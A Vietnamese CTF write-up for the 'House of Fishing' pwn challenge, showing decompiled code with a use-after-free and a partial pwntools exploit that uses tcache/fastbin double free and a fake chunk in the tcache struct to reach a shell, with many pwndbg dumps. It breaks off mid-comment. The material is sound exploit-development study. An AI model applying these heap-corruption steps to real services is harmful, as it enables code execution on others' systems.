# HOUSE OF FISHING

### Checksec
```bash
File:     /home/huhu/TRX-CTF-2026/pwn/house-of-fishing/attachments/pwn_hof/chall_patched
Arch:     amd64
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
RUNPATH:    b'.'
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
```

### RE

#### Hàm main
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  setup(argc, argv, envp);
  while ( 1 )
  {
    menu();
    switch ( (unsigned int)get_choice() )
    {
      case 1u:
        create();
        break;
      case 2u:
        update();
        break;
      case 3u:
        delete();
        break;
      case 4u:
        copy();
        break;
      case 5u:
        win();
        break;
      default:
        puts("invalid choice");
        break;
    }
  }
}
```
#### Hàm create

```c
__int64 create()
{
  int idx; // [rsp+0h] [rbp-10h]
  unsigned int size; // [rsp+4h] [rbp-Ch]
  void *size_4; // [rsp+8h] [rbp-8h]

  idx = get_idx();
  size = get_size();
  size_4 = malloc(size);
  printf("allocated size: %d\n", size);
  ptrs[idx] = size_4;
  sizes[idx] = size;
  return size;
}
```

#### Hàm update

```c
__int64 update()
{
  int idx; // [rsp+Ch] [rbp-4h]

  idx = get_idx();
  printf("enter %d bytes: ", sizes[idx]);
  return read_exactly(0, ptrs[idx], (unsigned int)sizes[idx]);  
}
```

#### Hàm delete

```c
void delete()
{
  int idx; // [rsp+Ch] [rbp-4h]

  idx = get_idx();
  free((void *)ptrs[idx]);      //UAF khi không remove con trỏ
}
```

#### Hàm copy

```c
void *copy()
{
  int v0; // eax
  int idx; // [rsp+8h] [rbp-8h]
  int v3; // [rsp+Ch] [rbp-4h]

  idx = get_idx();
  v3 = get_idx();
  v0 = sizes[idx];
  if ( sizes[v3] <= v0 )
    v0 = sizes[v3];
  return memcpy((void *)ptrs[idx], (const void *)ptrs[v3], v0);
}
```
#### Hàm win

```c
int win()
{
  if ( *(_QWORD *)admin != 0xDEADBEEFDEADCAFELL )
    die("admin");
  puts("good boy");
  return system("/bin/sh");
}
```

### Test Bug
Mình nhận ra có thể dùng bug để có thể làm cho ptrs nhận các giá trị chunk tùy ý như sau:
```python
for i in range(8):
    create(i, 0x10)
'''
pwndbg> bins
tcachebins
0x20 [  7]: 0x56117992e380 —▸ 0x56117992e360 —▸ 0x56117992e340 —▸ 0x56117992e320 —▸ 0x56117992e2e0 —▸ 0x56117992e2c0 —▸ 0x56117992e2a0 ◂— 0
fastbins
empty
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> tel &ptrs 30
00:0000│     0x56116f06a060 (ptrs) —▸ 0x56117992e2a0 ◂— 0x56117992e
01:0008│     0x56116f06a068 (ptrs+8) —▸ 0x56117992e2c0 ◂— 0x561418857b8e
02:0010│     0x56116f06a070 (ptrs+16) —▸ 0x56117992e2e0 ◂— 0x561418857bee
03:0018│     0x56116f06a078 (ptrs+24) —▸ 0x56117992e300 ◂— 0
04:0020│     0x56116f06a080 (ptrs+32) —▸ 0x56117992e320 ◂— 0x561418857bce
05:0028│     0x56116f06a088 (ptrs+40) —▸ 0x56117992e340 ◂— 0x561418857a0e
06:0030│     0x56116f06a090 (ptrs+48) —▸ 0x56117992e360 ◂— 0x561418857a6e
07:0038│     0x56116f06a098 (ptrs+56) —▸ 0x56117992e380 ◂— 0x561418857a4e
08:0040│     0x56116f06a0a0 (ptrs+64) ◂— 0
... ↓     21 skipped
pwndbg>
'''
# Giữ chunk 3 làm target.
for i in [0, 1, 2, 4, 5, 6, 7]:
    delete(i)

#Tcache 0x20 đầy, nên chunk 3 vào fastbin.
delete(3)


'''
pwndbg> bins
tcachebins
0x20 [  7]: 0x591ff90c8380 —▸ 0x591ff90c8360 —▸ 0x591ff90c8340 —▸ 0x591ff90c8320 —▸ 0x591ff90c82e0 —▸ 0x591ff90c82c0 —▸ 0x591ff90c82a0 ◂— 0
fastbins
0x20: 0x591ff90c82f0 ◂— 0 //chunk 3
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> tel &ptrs 30
00:0000│     0x591fcfddf060 (ptrs) —▸ 0x591ff90c82a0 ◂— 0x591ff90c8
01:0008│     0x591fcfddf068 (ptrs+8) —▸ 0x591ff90c82c0 ◂— 0x591a68f31268
02:0010│     0x591fcfddf070 (ptrs+16) —▸ 0x591ff90c82e0 ◂— 0x591a68f31208
03:0018│     0x591fcfddf078 (ptrs+24) —▸ 0x591ff90c8300 ◂— 0x591ff90c8
04:0020│     0x591fcfddf080 (ptrs+32) —▸ 0x591ff90c8320 ◂— 0x591a68f31228
05:0028│     0x591fcfddf088 (ptrs+40) —▸ 0x591ff90c8340 ◂— 0x591a68f313e8
06:0030│     0x591fcfddf090 (ptrs+48) —▸ 0x591ff90c8360 ◂— 0x591a68f31388
07:0038│     0x591fcfddf098 (ptrs+56) —▸ 0x591ff90c8380 ◂— 0x591a68f313a8
08:0040│     0x591fcfddf0a0 (ptrs+64) ◂— 0
... ↓     21 skipped
pwndbg>
'''
# Chunk 7 vẫn còn trong tcache.s
# Xóa key rồi free lần nữa để chunk 7 vào fastbin.
update(7, b"\x00" * 0x10)
delete(7)
'''
pwndbg> bins
tcachebins
0x20 [  7]: 0x5f56c6e2b380 —▸ 0x5f56c6e2b2f0 ◂— 0x5f56c6e2b
fastbins
0x20: 0x5f56c6e2b370 —▸ 0x5f56c6e2b2f0 ◂— 0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> tel &ptrs 30
00:0000│     0x5f5697ba6060 (ptrs) —▸ 0x5f56c6e2b2a0 ◂— 0x5f56c6e2b
01:0008│     0x5f5697ba6068 (ptrs+8) —▸ 0x5f56c6e2b2c0 ◂— 0x5f53338edc8b
02:0010│     0x5f5697ba6070 (ptrs+16) —▸ 0x5f56c6e2b2e0 ◂— 0x5f53338edceb
03:0018│     0x5f5697ba6078 (ptrs+24) —▸ 0x5f56c6e2b300 ◂— 0x5f56c6e2b
04:0020│     0x5f5697ba6080 (ptrs+32) —▸ 0x5f56c6e2b320 ◂— 0x5f53338edccb
05:0028│     0x5f5697ba6088 (ptrs+40) —▸ 0x5f56c6e2b340 ◂— 0x5f53338edd0b
06:0030│     0x5f5697ba6090 (ptrs+48) —▸ 0x5f56c6e2b360 ◂— 0x5f53338edd6b
07:0038│     0x5f5697ba6098 (ptrs+56) —▸ 0x5f56c6e2b380 ◂— 0x5f53338edcdb   // chunk 7 trỏ vào chunk 3 ở fastbins, nên khi hijack ptr và free chunk7 sẽ lấy chunk3-0x10 
08:0040│     0x5f5697ba60a0 (ptrs+64) ◂— 0                                  // đây là technique exploit ta sẽ sử dụng
... ↓     21 skipped
pwndbg>
'''
# Tcache pop chunk 7, rồi pop target.
create(7, 0x10)
create(9, 0x10)

r.interactive()
```

### Exploitation

Binary này không cho phép chúng ta leak được địa chỉ heap của chương trình nên ta phải tìm cách bypass safelinking của tcache bins hoặc là tìm 1 target khác để khai thác chương trình. Vì mình không tìm ra được cách để bypass được safelinking nên mình sẽ chọn target là tcache->entries[63], vì đây là target gần nhất với các ptrs mà mình có thể kiểm soát, việc mình cần làm là ghi raw ptr vào tcache->entries, khiến chương trình nghĩ đây là địa chỉ ở đầu head của bins 0x400 sau đó malloc cho mình vùng nhớ đó và mình ghi đè admin thành 0xdeadbeefdeadcafe và drop shell.

Vậy là mình sẽ fake chunk ở tcache->entries[63] để fastbins coi đó như 1 chunk, và làm đẩy tcache, hijack ptr đang trỏ tới tcache->entries[63] + 0x10 (khi vào fastbins sẽ thành tcache->entries[63]). </br>
Khi ptr đó bị free 2 lần, nó vào tcache nhưng ptr cũ vẫn trỏ tới chunk ở fastbins, fastbins decode lại và sẽ ra chunk đó - 0x10.</br>

```python
#!/usr/bin/env python3

from pwn import *

elf = ELF("./chall_patched")
libc = ELF("libc.so.6")
ld = ELF("ld-linux-x86-64.so.2")

'''
Arch:     amd64
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
RUNPATH:    b'.'
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
'''
gs = '''
c
set solib-search-path /home/huhu/TRX-CTF-2026/pwn/house-of-fishing/attachments/pwn_hof/
'''

context.binary = elf
context.log_level = 'debug'

def start():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gs)
    else:
        return process(elf.path)



r = start()

def choice(index):
    r.sendlineafter(b"enter your choice: ", str(index).encode())
def create(index,size):
    choice(1)
    r.sendlineafter(b"enter index: ", str(index).encode())
    r.sendlineafter(b"enter size: ", str(size).encode())

def delete(index):
    choice(3)
    r.sendlineafter(b"enter index: ", str(index).encode())

def copy(index1, index2):
    choice(4)
    r.sendlineafter(b"enter index: ", str(index1).encode())
    r.sendlineafter(b"enter index: ", str(index2).encode())

def update(index, data):
    choice(2)
    r.sendlineafter(b"enter index: ", str(index).encode())
    r.sendlineafter(b": ", data)
def win():
    choice(5)


'''
Khi làm 1 bài tcache với bug là UAF,
Ta sẽ thường allocate 2 chunk rồi free 2 chunk đó vào tcache để sửa giá trị của chunk dưới cùng của freelist,
Khi đó ta sẽ sửa giá trị đó theo công thức decoded = (heap >> 12) ^ target 
với target là địa chỉ admin, rồi ghi 0xdeadbeefdeadcafe để trigger win
Tuy nhiên trong chall này, ta không thể leak được giá trị của heap, vì vậy ta phải tìm 1 target chung gian để exploit.
Target đó chính là tcache->entries, là các địa chỉ raw heap ở đầu head của mỗi freelist chunk size khác nhau trong tcache 
'''

'''
Flow sẽ là tạo 1 chunk fake
'''


# Phase 1: tcache dup 0x20
for i in range(8):
    create(i, 0x10)

for i in range(7, -1, -1):
    delete(i)

'''
0x5c5ae5cec290  0x0000000000000000      0x0000000000000021      ........!.......         <-- fastbins[0x20][0]
0x5c5ae5cec2a0  0x00000005c5ae5cec      0x0000000000000000      .\..............
0x5c5ae5cec2b0  0x0000000000000000      0x0000000000000021      ........!.......
0x5c5ae5cec2c0  0x00005c5f20609e0c      0xb0618b1aa2b38f35      ..` _\..5.....a.         <-- tcachebins[0x20][0/7]
0x5c5ae5cec2d0  0x0000000000000000      0x0000000000000021      ........!.......
0x5c5ae5cec2e0  0x00005c5f20609fec      0xb0618b1aa2b38f35      ..` _\..5.....a.         <-- tcachebins[0x20][1/7]
0x5c5ae5cec2f0  0x0000000000000000      0x0000000000000021      ........!.......
0x5c5ae5cec300  0x00005c5f20609fcc      0xb0618b1aa2b38f35      ..` _\..5.....a.         <-- tcachebins[0x20][2/7]
0x5c5ae5cec310  0x0000000000000000      0x0000000000000021      ........!.......
0x5c5ae5cec320  0x00005c5f20609fac      0xb0618b1aa2b38f35      ..` _\..5.....a.         <-- tcachebins[0x20][3/7]
0x5c5ae5cec330  0x0000000000000000      0x0000000000000021      ........!.......
0x5c5ae5cec340  0x00005c5f20609f8c      0xb0618b1aa2b38f35      ..` _\..5.....a.         <-- tcachebins[0x20][4/7]
0x5c5ae5cec350  0x0000000000000000      0x0000000000000021      ........!.......
0x5c5ae5cec360  0x00005c5f20609f6c      0xb0618b1aa2b38f35      l.` _\..5.....a.         <-- tcachebins[0x20][5/7]
0x5c5ae5cec370  0x0000000000000000      0x0000000000000021      ........!.......
0x5c5ae5cec380  0x00000005c5ae5cec      0xb0618b1aa2b38f35      .\......5.....a.         <-- tcachebins[0x20][6/7]
0x5c5ae5cec390  0x0000000000000000      0x0000000000020c71      ........q.......         <-- Top chunk
pwndbg> bins
tcachebins
0x20 [  7]: 0x5c5ae5cec2c0(index1) —▸ 0x5c5ae5cec2e0(index2) —▸ 0x5c5ae5cec300(index3) —▸ 0x5c5ae5cec320(index4) —▸ 0x5c5ae5cec340(index5) —▸ 0x5c5ae5cec360(index6) —▸ 0x5c5ae5cec380(index7) ◂— 0
fastbins
0x20: 0x5c5ae5cec290(header của index0) ◂— 0  
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> tel &ptrs 20
00:0000│     0x5c5ab5cb0060 (ptrs) —▸ 0x5c5ae5cec2a0(index0) ◂— 0x5c5ae5cec
01:0008│     0x5c5ab5cb0068 (ptrs+8) —▸ 0x5c5ae5cec2c0(index1) ◂— 0x5c5f20609e0c
02:0010│     0x5c5ab5cb0070 (ptrs+16) —▸ 0x5c5ae5cec2e0(index2) ◂— 0x5c5f20609fec
03:0018│     0x5c5ab5cb0078 (ptrs+24) —▸ 0x5c5ae5cec300(index3) ◂— 0x5c5f20609fcc
04:0020│     0x5c5ab5cb0080 (ptrs+32) —▸ 0x5c5ae5cec320(index4) ◂— 0x5c5f20609fac
05:0028│     0x5c5ab5cb0088 (ptrs+40) —▸ 0x5c5ae5cec340(index5) ◂— 0x5c5f20609f8c
06:0030│     0x5c5ab5cb0090 (ptrs+48) —▸ 0x5c5ae5cec360(index6) ◂— 0x5c5f20609f6c
07:0038│     0x5c5ab5cb0098 (ptrs+56) —▸ 0x5c5ae5cec380(index7) ◂— 0x5c5ae5cec
08:0040│     0x5c5ab5cb00a0 (ptrs+64) ◂— 0
... ↓     11 skipped
pwndbg>
'''

update(6, b"\x00" * 0x10)
'''
0x5888f98b9290  0x0000000000000000      0x0000000000000021      ........!.......         <-- fastbins[0x20][0]
0x5888f98b92a0  0x00000005888f98b9      0x0000000000000000      ................
0x5888f98b92b0  0x0000000000000000      0x0000000000000021      ........!.......
0x5888f98b92c0  0x0000588d71040a59      0x5fb32c05b3e560ef      Y..q.X...`...,._         <-- tcachebins[0x20][0/7]
0x5888f98b92d0  0x0000000000000000      0x0000000000000021      ........!.......
0x5888f98b92e0  0x0000588d71040bb9      0x5fb32c05b3e560ef      ...q.X...`...,._         <-- tcachebins[0x20][1/7]
0x5888f98b92f0  0x0000000000000000      0x0000000000000021      ........!.......
0x5888f98b9300  0x0000588d71040b99      0x5fb32c05b3e560ef      ...q.X...`...,._         <-- tcachebins[0x20][2/7]
0x5888f98b9310  0x0000000000000000      0x0000000000000021      ........!.......
0x5888f98b9320  0x0000588d71040bf9      0x5fb32c05b3e560ef      ...q.X...`...,._         <-- tcachebins[0x20][3/7]
0x5888f98b9330  0x0000000000000000      0x0000000000000021      ........!.......
0x5888f98b9340  0x0000588d71040bd9      0x5fb32c05b3e560ef      ...q.X...`...,._         <-- tcachebins[0x20][4/7]
0x5888f98b9350  0x0000000000000000      0x0000000000000021      ........!.......
0x5888f98b9360  0x0000000000000000      0x0000000000000000      ................         <-- tcachebins[0x20][5/7]
0x5888f98b9370  0x0000000000000000      0x0000000000000021      ........!.......
0x5888f98b9380  0x00000005888f98b9      0x5fb32c05b3e560ef      .........`...,._
0x5888f98b9390  0x0000000000000000      0x0000000000020c71      ........q.......         <-- Top chunk
'''

delete(6)
# Free lại lần nữa để vào tcache, từ đây, nếu như fengshui đúng như technique ở trên, ta có thể làm cho chunk malloc trả về là chunk đó - 0x10, tuy nhiên, malloc sẽ nhận ra vấn đề và ABORT hoặc SIGSEGV nếu ta không fake chunk, vì vậy ta phải fake chunk tại H + a280 để ta có thể lấy chunk tại đó. 

'''
0x5f3deafca290  0x0000000000000000      0x0000000000000021      ........!.......         <-- tcachebins[0x20][6/7], fastbins[0x20][1]
0x5f3deafca2a0  0x00000005f3deafca      0x0000000000000000      ................
0x5f3deafca2b0  0x0000000000000000      0x0000000000000021      ........!.......
0x5f3deafca2c0  0x00005f3819220d2a      0x1961097b535bd763      *.".8_..c.[S{.a.         <-- tcachebins[0x20][0/7]
0x5f3deafca2d0  0x0000000000000000      0x0000000000000021      ........!.......
0x5f3deafca2e0  0x00005f3819220cca      0x1961097b535bd763      ..".8_..c.[S{.a.         <-- tcachebins[0x20][1/7]
0x5f3deafca2f0  0x0000000000000000      0x0000000000000021      ........!.......
0x5f3deafca300  0x00005f3819220cea      0x1961097b535bd763      ..".8_..c.[S{.a.         <-- tcachebins[0x20][2/7]
0x5f3deafca310  0x0000000000000000      0x0000000000000021      ........!.......
0x5f3deafca320  0x00005f3819220c8a      0x1961097b535bd763      ..".8_..c.[S{.a.         <-- tcachebins[0x20][3/7]
0x5f3deafca330  0x0000000000000000      0x0000000000000021      ........!.......
0x5f3deafca340  0x00005f3819220caa      0x1961097b535bd763      ..".8_..c.[S{.a.         <-- tcachebins[0x20][4/7]
0x5f3deafca350  0x0000000000000000      0x0000000000000021      ........!.......         <-- fastbins[0x20][0]
0x5f3deafca360  0x00005f3819220d5a      0x0000000000000000      Z.".8_..........         <-- tcachebins[0x20][5/7]
0x5f3deafca370  0x0000000000000000      0x0000000000000021      ........!.......
0x5f3deafca380  0x00000005f3deafca      0x1961097b535bd763      ........c.[S{.a.
0x5f3deafca390  0x0000000000000000      0x0000000000020c71      ........q.......         <-- Top chunk

- Vì 0x00005f3819220d5a = (0x5f3deafca360 >> 12) ^ 0x5f3deafca290 tức encode = (pos >> 12) ^ target nên hiện tại index6 đang trỏ tới index0 do index0 đang là header của fastbins

pwndbg> bins
tcachebins
0x20 [  7]: 0x5f3deafca2c0(index1) —▸ 0x5f3deafca2e0(index2) —▸ 0x5f3deafca300(index3) —▸ 0x5f3deafca320(index4) —▸ 0x5f3deafca340(index5) —▸ 0x5f3deafca360(index6) —▸ 0x5f3deafca290(header index 0 và index0 bị free 2 lần) ◂— 0x5f3deafca
fastbins
0x20: 0x5f3deafca350(header của chunk6) —▸ 0x5f3deafca290(index0) ◂— 0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> tel &ptrs 20
00:0000│     0x5f3dc5e78060 (ptrs) —▸ 0x5f3deafca2a0(index0) ◂— 0x5f3deafca
01:0008│     0x5f3dc5e78068 (ptrs+8) —▸ 0x5f3deafca2c0(index1) ◂— 0x5f3819220d2a
02:0010│     0x5f3dc5e78070 (ptrs+16) —▸ 0x5f3deafca2e0(index2) ◂— 0x5f3819220cca
03:0018│     0x5f3dc5e78078 (ptrs+24) —▸ 0x5f3deafca300(index3) ◂— 0x5f3819220cea
04:0020│     0x5f3dc5e78080 (ptrs+32) —▸ 0x5f3deafca320(index4) ◂— 0x5f3819220c8a
05:0028│     0x5f3dc5e78088 (ptrs+40) —▸ 0x5f3deafca340(index5) ◂— 0x5f3819220caa
06:0030│     0x5f3dc5e78090 (ptrs+48) —▸ 0x5f3deafca360(index6) ◂— 0x5f3819220d5a
07:0038│     0x5f3dc5e78098 (ptrs+56) —▸ 0x5f3deafca380(index7) ◂— 0x5f3deafca
08:0040│     0x5f3dc5e780a0 (ptrs+64) ◂— 0
... ↓     11 skipped
pwndbg>
'''

for i in range(9):
    create(i, 0x10)

'''

pwndbg> tel &ptrs 20
00:0000│     0x55c080330060 (ptrs) —▸ 0x55c0b0a242c0(1) ◂— 0x55c5eca948c4
01:0008│     0x55c080330068 (ptrs+8) —▸ 0x55c0b0a242e0(2) ◂— 0x55c5eca94924
02:0010│     0x55c080330070 (ptrs+16) —▸ 0x55c0b0a24300(3) ◂— 0x55c5eca94904
03:0018│     0x55c080330078 (ptrs+24) —▸ 0x55c0b0a24320(4) ◂— 0x55c5eca94964
04:0020│     0x55c080330080 (ptrs+32) —▸ 0x55c0b0a24340(5) ◂— 0x55c5eca94944
05:0028│     0x55c080330088 (ptrs+40) —▸ 0x55c0b0a24360(6) ◂— 0x55c5eca948b4
06:0030│     0x55c080330090 (ptrs+48) —▸ 0x55c0b0a24290(0) ◂— 0
07:0038│     0x55c080330098 (ptrs+56) —▸ 0x55c0b0a24360(6) ◂— 0x55c5eca948b4
08:0040│     0x55c0803300a0 (ptrs+64) —▸ 0x55c0b0a242a0(0) ◂— 0
09:0048│     0x55c0803300a8 (ptrs+72) ◂— 0
... ↓     10 skipped
pwndbg>

Before:
pwndbg> bins
tcachebins
0x20 [  7]: 0x55c0b0a242c0(1) —▸ 0x55c0b0a242e0(2) —▸ 0x55c0b0a24300(3) —▸ 0x55c0b0a24320(4) —▸ 0x55c0b0a24340(5) —▸ 0x55c0b0a24360(6) —▸ 0x55c0b0a24290(0) ◂— 0x55c0b0a24
fastbins
0x20: 0x55c0b0a24350(6) —▸ 0x55c0b0a24290(0) ◂— 0
'''

# Phase 2: tạo overlap/metadata corruption
create(67, 0x20)

for _ in range(106):
    create(255, 0x4f0)

create(99, 0x400)

delete(99)
delete(67)
copy(99, 67)
create(99, 0x400)

'''
p67 = 0x612cc53c83a0
p99 = 0x612cc53e95d0

Sau khi:

delete(99)
delete(67)
copy(99, 67)


p67:
0x612cc53c83a0: 0x0000000612cc53c8  0x2029521b1d9e4d78

p99:
0x612cc53e95d0: 0x0000000612cc53c8  0x2029521b1d9e4d78

Ta có:
0x0000000612cc53c8 = (0x612cc53e95d0 >> 12 ) ^ 0x21

và vì chunk này ở đầu head, nên nó sẽ là giá trị nằm ở tcache->entries[63]

'''

'''
pwndbg> vis -a
0x55d2c2f84000  0x0000000000000000      0x0000000000000291      ................
0x55d2c2f84010  0x0000000000010000      0x0000000000000000      ................
0x55d2c2f84020  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84030  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84040  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84050  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84060  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84070  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84080  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84090  0x000000055d2c2f84      0x000055d2c2f843a0      ./,].....C...U..
0x55d2c2f840a0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f840b0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f840c0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f840d0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f840e0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f840f0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84100  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84110  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84120  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84130  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84140  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84150  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84160  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84170  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84180  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84190  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f841a0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f841b0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f841c0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f841d0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f841e0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f841f0  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84200  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84210  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84220  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84230  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84240  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84250  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84260  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84270  0x0000000000000000      0x0000000000000000      ................
0x55d2c2f84280  0x0000000000000000      0x0000000000000021      ........!.......
pwndbg>                                (tcache->entries[63])
'''

# Phase 3: chuẩn bị pointer-table corruption

create(50, 0x10)
#tạo 1 chunk nữa
for i in range(6):
    delete(i)
# Làm đầy tcache
delete(50)
# Làm đầy tcache
update(8, flat({8: 0x21}))
#fake metadata
delete(6)
#vì ptrs[6] trỏ tới Heap+290, glibc thấy fake metadata và tcache đã đầy=>vào fastbins
'''
### 1. Tcache

Khi free chunk vào tcache:

e->next = PROTECT_PTR(&e->next, tcache->entries[idx]);
tcache->entries[idx] = e;

### 2. Fastbin

Khi free chunk vào fastbin:

p->fd = PROTECT_PTR(&p->fd, old_fastbin_head);
fastbin_head = p;

'''
'''
pwndbg> vis
0x5b91cb002000  0x0000000000000000      0x0000000000000291      ................
0x5b91cb002010  0x0000000000010007      0x0000000000000000      ................
0x5b91cb002020  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002030  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002040  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002050  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002060  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002070  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002080  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002090  0x00005b91cb023aa0      0x00005b91cb0023a0      .:...[...#...[..
0x5b91cb0020a0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0020b0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0020c0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0020d0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0020e0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0020f0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002100  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002110  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002120  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002130  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002140  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002150  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002160  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002170  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002180  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002190  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0021a0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0021b0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0021c0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0021d0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0021e0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb0021f0  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002200  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002210  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002220  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002230  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002240  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002250  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002260  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002270  0x0000000000000000      0x0000000000000000      ................
0x5b91cb002280  0x0000000000000000      0x0000000000000021      ........!.......         <-- fastbins[0x20][0]
Not all chunks were shown, see `vis --help` for more information.
pwndbg> bins
tcachebins
0x20 [  7]: 0x5b91cb023aa0 —▸ 0x5b91cb023a80 —▸ 0x5b91cb023a60 —▸ 0x5b91cb023a40 —▸ 0x5b91cb023a20 —▸ 0x5b91cb023a00 —▸ 0x5b91cb0239e0 ◂— 0x5b91cb002 /* '!' */
0x30 [  1]: 0x5b91cb0023a0 ◂— 0
0x410 [  0]: 0x21
fastbins
0x20: 0x5b91cb002280 ◂— 0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> dq 0x5b91cb002280
00005b91cb002280     0000000000000000 0000000000000021
00005b91cb002290     00000005b91cb002 0000000000000000
00005b91cb0022a0     6161616261616161 0000000000000021
00005b91cb0022b0     0000000000000000 0000000000000021


//Tạo fake chunk ở đây
// Khi mà ptrs[8] để thành padding + 0x21, chương trình sẽ thấy chunk 0x5b91cb002280 giống 1 chunk khi có metadata là 0x21 và metadata của chunk kế tiếp là 0x21 và free chunk đó vào fastbins  
pwndbg> tel &ptrs 60
00:0000│     0x5b9199722060 (ptrs) —▸ 0x5b91cb0022c0 ◂— 0x5b94721c92e2
01:0008│     0x5b9199722068 (ptrs+8) —▸ 0x5b91cb0022e0 ◂— 0x5b94721c9302
02:0010│     0x5b9199722070 (ptrs+16) —▸ 0x5b91cb002300 ◂— 0x5b94721c9322
03:0018│     0x5b9199722078 (ptrs+24) —▸ 0x5b91cb002320 ◂— 0x5b94721c9342
04:0020│     0x5b9199722080 (ptrs+32) —▸ 0x5b91cb002340 ◂— 0x5b94721c9362
05:0028│     0x5b9199722088 (ptrs+40) —▸ 0x5b91cb002360 ◂— 0x5b94721c9292
06:0030│     0x5b9199722090 (ptrs+48) —▸ 0x5b91cb002290 ◂— 0x5b91cb002
07:0038│     0x5b9199722098 (ptrs+56) —▸ 0x5b91cb002360 ◂— 0x5b94721c9292
08:0040│     0x5b91997220a0 (ptrs+64) —▸ 0x5b91cb0022a0 ◂— 'aaaabaaa!'                    //Cố ý tạo fake chunk
09:0048│     0x5b91997220a8 (ptrs+72) ◂— 0
... ↓     40 skipped
32:0190│     0x5b91997221f0 (ptrs+400) —▸ 0x5b91cb0239e0 ◂— 0x21 /* '!' */
33:0198│     0x5b91997221f8 (ptrs+408) —▸ 0x5b91cb023a00 ◂— 0x5b94721e89c3
34:01a0│     0x5b9199722200 (ptrs+416) —▸ 0x5b91cb023a20 ◂— 0x5b94721e8a23
35:01a8│     0x5b9199722208 (ptrs+424) —▸ 0x5b91cb023a40 ◂— 0x5b94721e8a03
36:01b0│     0x5b9199722210 (ptrs+432) —▸ 0x5b91cb023a60 ◂— 0x5b94721e8a63
37:01b8│     0x5b9199722218 (ptrs+440) —▸ 0x5b91cb023a80 ◂— 0x5b94721e8a43
38:01c0│     0x5b9199722220 (ptrs+448) —▸ 0x5b91cb023aa0 ◂— 0x5b94721e8aa3
39:01c8│     0x5b9199722228 (ptrs+456) ◂— 0
... ↓     2 skipped
pwndbg>
'''
'''
tạo fake chunk với mục tiêu là:

malloc(0x10) -> 0x5b91cb002280

